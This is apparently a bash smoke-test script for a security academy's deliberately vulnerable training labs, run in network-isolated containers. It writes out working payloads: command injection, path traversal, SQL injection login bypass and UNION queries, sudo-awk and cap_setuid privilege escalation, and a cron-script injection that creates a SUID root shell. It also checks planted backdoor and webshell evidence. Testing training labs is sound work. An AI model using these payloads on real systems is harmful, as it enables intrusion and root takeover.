#!/usr/bin/env bash
# Smoke test for the newest academy labs: build each image, run it standalone
# (no academy service, no shared attacker container), plant a known flag the way
# the lab manager does (docker exec as root), run the documented exploit and check
# the flag comes back. Cleans up its own containers.
#
#   bash scripts/smoke.sh            # build + test all covered labs
#   bash scripts/smoke.sh --no-build # skip docker build (images already present)
#
# Needs access to the docker daemon. If your user reaches docker via the group,
# run it as:  sg docker -c "bash scripts/smoke.sh"
set -u
cd "$(dirname "$0")/.."
LABS_DIR="content/labs"
BUILD=1; [ "${1:-}" = "--no-build" ] && BUILD=0
FAILED=0
pass(){ echo "  PASS: $1"; }
fail(){ echo "  FAIL: $1"; FAILED=1; }

plant(){ # container path owner mode value  -- mirrors Manager.plantFlag (exec as root)
  docker exec -u 0 -e P="$2" -e O="$3" -e M="$4" -e F="$5" "$1" sh -c \
    'mkdir -p "$(dirname "$P")"; printf "%s\n" "$F" > "$P"; if [ -n "$O" ]; then chown "$O" "$P"; fi; chmod "$M" "$P"'
}
http(){ docker exec -i "$1" python3 -; }  # feed a python client on stdin; talks to 127.0.0.1:80

build(){ [ "$BUILD" = 0 ] || docker build -q -t "$1" "$LABS_DIR/$2" >/dev/null || { echo "building $2 failed"; exit 1; }; }
# no network: these machines are vulnerable on purpose, and every check runs inside them
run(){ docker rm -f "$1" >/dev/null 2>&1; docker run -d --name "$1" --pull never --cap-drop MKNOD --network none --memory 256m --pids-limit 512 "$2" >/dev/null || exit 1; sleep 2; }

cleanup(){ docker rm -f sm-w02 sm-w01 sm-f06 sm-pe01 sm-w03 sm-pe02 sm-blueir >/dev/null 2>&1; }
trap cleanup EXIT
cleanup

echo "###### W02 command injection + path traversal ######"
build academy-lab/w02-cmdi-nettools:latest w02-cmdi/app
run sm-w02 academy-lab/w02-cmdi-nettools:latest
plant sm-w02 /app/data/rce.txt web:web 0600 "RCE_FLAG_123"
plant sm-w02 /srv/config/secret.conf web:web 0640 "LFI_FLAG_456"
http sm-w02 <<'PY' | grep -q "RCE_FLAG_123" && pass "cmdi reads rce.txt" || fail "cmdi"
import urllib.request,urllib.parse
q=urllib.parse.urlencode({"host":"127.0.0.1; id; cat /app/data/rce.txt"})
print(urllib.request.urlopen("http://127.0.0.1/ping?"+q,timeout=5).read().decode())
PY
http sm-w02 <<'PY' | grep -q "LFI_FLAG_456" && pass "traversal reads secret.conf" || fail "traversal"
import urllib.request,urllib.parse
q=urllib.parse.urlencode({"p":"../../srv/config/secret.conf"})
print(urllib.request.urlopen("http://127.0.0.1/view?"+q,timeout=5).read().decode())
PY

echo "###### W01 SQL injection ######"
build academy-lab/w01-sqli-shop:latest w01-sqli/app
run sm-w01 academy-lab/w01-sqli-shop:latest
plant sm-w01 /app/data/login.txt "" 0644 "LOGIN_FLAG_AAA"
plant sm-w01 /app/data/union.txt "" 0644 "UNION_FLAG_BBB"
http sm-w01 <<'PY' | grep -q "LOGIN_FLAG_AAA" && pass "login bypass -> admin area" || fail "login bypass"
import urllib.request,urllib.parse,http.cookiejar
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.open("http://127.0.0.1/login",urllib.parse.urlencode({"utente":"admin'-- -","password":"x"}).encode(),timeout=5)
print(op.open("http://127.0.0.1/area",timeout=5).read().decode())
PY
http sm-w01 <<'PY' | grep -q "UNION_FLAG_BBB" && pass "UNION reads segreti.flag" || fail "UNION"
import urllib.request,urllib.parse
q=urllib.parse.urlencode({"q":"zzz' UNION SELECT nome, valore, 1 FROM segreti-- -"})
print(urllib.request.urlopen("http://127.0.0.1/?"+q,timeout=5).read().decode())
PY

echo "###### F06 passwords and hashes ######"
build academy-lab/f06-password-intranet:latest f06-password/intranet
run sm-f06 academy-lab/f06-password-intranet:latest
plant sm-f06 /home/sferri/user.txt sferri:sferri 0600 "USER_FLAG_SF"
docker exec sm-f06 busybox wget -qO- http://127.0.0.1/backup/utenti.sql | grep -q "0911054d8ad47cc256400031197f3e97" \
  && pass "db dump served, sferri md5 present" || fail "backup"
docker exec sm-f06 sh -c 'ls -l /var/backups/shadow.bak' | grep -q -- "-rw-r--r--" && pass "shadow.bak world-readable" || fail "shadow perms"
docker exec -u sferri sm-f06 cat /home/sferri/user.txt | grep -q "USER_FLAG_SF" && pass "sferri reads own flag" || fail "flag read"

echo "###### PE01 privilege escalation ######"
build academy-lab/pe01-sudo-cap-devbox:latest pe01-sudo-cap/box
run sm-pe01 academy-lab/pe01-sudo-cap-devbox:latest
plant sm-pe01 /home/dev/dev.txt dev:dev 0600 "PE_DEV"
plant sm-pe01 /root/root.txt root:root 0600 "PE_ROOT"
docker exec -u studente sm-pe01 sudo -n -u dev /usr/bin/awk 'BEGIN{system("cat /home/dev/dev.txt")}' 2>&1 \
  | grep -q "PE_DEV" && pass "studente->dev via sudo awk" || fail "awk privesc"
docker exec sm-pe01 getcap -r / 2>/dev/null | grep -q "/opt/dev/python3 cap_setuid" && pass "cap_setuid on python3" || fail "getcap"
docker exec -u dev sm-pe01 /opt/dev/python3 -c 'import os; os.setuid(0); os.system("cat /root/root.txt")' 2>&1 \
  | grep -q "PE_ROOT" && pass "dev->root via cap_setuid" || fail "cap privesc"

echo "###### W03 IDOR + broken access control ######"
build academy-lab/w03-idor-web:latest w03-idor/app
run sm-w03 academy-lab/w03-idor-web:latest
plant sm-w03 /app/data/idor.txt web:web 0640 "IDOR_FLAG_X1"
plant sm-w03 /app/data/admin.txt web:web 0640 "ADMIN_FLAG_Y2"
http sm-w03 <<'PY' | grep -q "IDOR_FLAG_X1" && pass "IDOR reads another customer's invoice" || fail "idor"
import urllib.request,urllib.parse,http.cookiejar
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.open("http://127.0.0.1/login",urllib.parse.urlencode({"utente":"mrossi","password":"autunno2025"}).encode(),timeout=5)
print(op.open("http://127.0.0.1/fattura?id=5100",timeout=5).read().decode())
PY
http sm-w03 <<'PY' | grep -q "ADMIN_FLAG_Y2" && pass "forced-browse /admin/export token" || fail "admin access"
import urllib.request,urllib.parse,http.cookiejar
op=urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
op.open("http://127.0.0.1/login",urllib.parse.urlencode({"utente":"mrossi","password":"autunno2025"}).encode(),timeout=5)
print(op.open("http://127.0.0.1/admin/export",timeout=5).read().decode())
PY
# authorization, not just leakage: an un-logged-in request must be bounced to /login
docker exec -i sm-w03 python3 - <<'PY' | grep -q "GUARD_OK" && pass "anonymous is redirected to login" || fail "anon guard"
import http.client
c=http.client.HTTPConnection("127.0.0.1",80,timeout=5)
c.request("GET","/fattura?id=5100")
r=c.getresponse()
print("GUARD_OK" if r.status==303 and "/login" in (r.getheader("Location") or "") else "LEAK %d"%r.status)
PY

echo "###### PE02 cron writable script ######"
build academy-lab/pe02-cron-opbox:latest pe02-cron/box
run sm-pe02 academy-lab/pe02-cron-opbox:latest
plant sm-pe02 /home/operatore/user.txt operatore:operatore 0600 "PE2_USER"
plant sm-pe02 /root/root.txt root:root 0600 "PE2_ROOT"
# structural checks (deterministic)
docker exec sm-pe02 id operatore | grep -q "staff2" && pass "operatore is in group staff2" || fail "group"
docker exec sm-pe02 sh -c 'ls -l /opt/manutenzione/pulizia.sh' | grep -q -- "-rwxrwxr-x" && pass "pulizia.sh is group-writable" || fail "script perms"
docker exec sm-pe02 cat /etc/cron.d/manutenzione | grep -q "root /opt/manutenzione/pulizia.sh" && pass "root cron entry present" || fail "cron entry"
docker exec -u operatore sm-pe02 cat /home/operatore/user.txt | grep -q "PE2_USER" && pass "operatore reads own flag" || fail "user flag"
# dynamic check: inject as operatore, wait for the root cron, grab a SUID shell
docker exec -u operatore sm-pe02 sh -c 'printf "%s\n" "cp /bin/bash /tmp/rootbash" "chmod 4755 /tmp/rootbash" >> /opt/manutenzione/pulizia.sh'
ok=0
for i in $(seq 1 18); do
  sleep 5
  if docker exec sm-pe02 sh -c 'ls -l /tmp/rootbash 2>/dev/null' | grep -q -- "-rwsr-xr-x"; then ok=1; break; fi
done
[ "$ok" = 1 ] && pass "root cron ran: /tmp/rootbash is SUID root" || fail "cron did not run in time"
if [ "$ok" = 1 ]; then
  docker exec -u operatore sm-pe02 /tmp/rootbash -p -c 'id; cat /root/root.txt' 2>&1 \
    | grep -q "PE2_ROOT" && pass "operatore->root via SUID bash reads root.txt" || fail "suid root shell"
fi

echo "###### BLUE-IR incident response (defensive: evidence is present and reachable) ######"
build academy-lab/blue-ir-box:latest blue-ir/box
run sm-blueir academy-lab/blue-ir-box:latest
# the manager plants the staged-exfil flag at a hidden path as root (0600)
plant sm-blueir /var/tmp/.cache/.s/loot.txt root:root 0600 "EXFIL_FLAG_BLUE"
# IOC evidence must exist and name the attacker IP, so the analyst can find it
docker exec sm-blueir grep -q "Accepted password for backupsvc from 10.66.66.66" /var/log/auth.log \
  && pass "auth.log shows the backdoor login from the attacker IP" || fail "auth.log"
docker exec sm-blueir grep -q "img0x9.php" /var/log/nginx/access.log \
  && pass "access.log records the webshell hits" || fail "access.log"
docker exec sm-blueir test -f /var/www/html/uploads/img0x9.php \
  && pass "webshell evidence present in webroot" || fail "webshell file"
docker exec sm-blueir sh -c "awk -F: '\$3==0{print \$1}' /etc/passwd | grep -qx backupsvc" \
  && pass "UID-0 backdoor account backupsvc present" || fail "backdoor account"
docker exec sm-blueir grep -q "10.66.66.66" /etc/cron.d/apache-maint \
  && pass "rogue cron persistence present" || fail "cron file"
docker exec sm-blueir grep -q "attacker@kali" /root/.ssh/authorized_keys \
  && pass "unauthorized root SSH key present" || fail "authorized_keys"
docker exec sm-blueir grep -q "/var/tmp/.cache/.s" /home/backupsvc/.bash_history \
  && pass "attacker history leads to the staged data" || fail "bash_history breadcrumb"
# the SOC analyst (soc) must be able to reach the logs (adm group) and the flag (sudo)
docker exec -u soc sm-blueir sh -c 'id -nG | tr " " "\n" | grep -qx adm' \
  && pass "soc is in the adm group (can read logs)" || fail "soc adm group"
docker exec -u soc sm-blueir head -c0 /var/log/auth.log 2>/dev/null \
  && pass "soc can read /var/log/auth.log directly" || fail "soc log read"
docker exec -u soc sm-blueir sudo -n cat /var/tmp/.cache/.s/loot.txt 2>/dev/null \
  | grep -q "EXFIL_FLAG_BLUE" && pass "soc recovers the staged-exfil flag via sudo" || fail "flag via sudo"

echo
[ "$FAILED" = 0 ] && echo "ALL SMOKE CHECKS PASSED" || { echo "SOME CHECKS FAILED"; exit 1; }
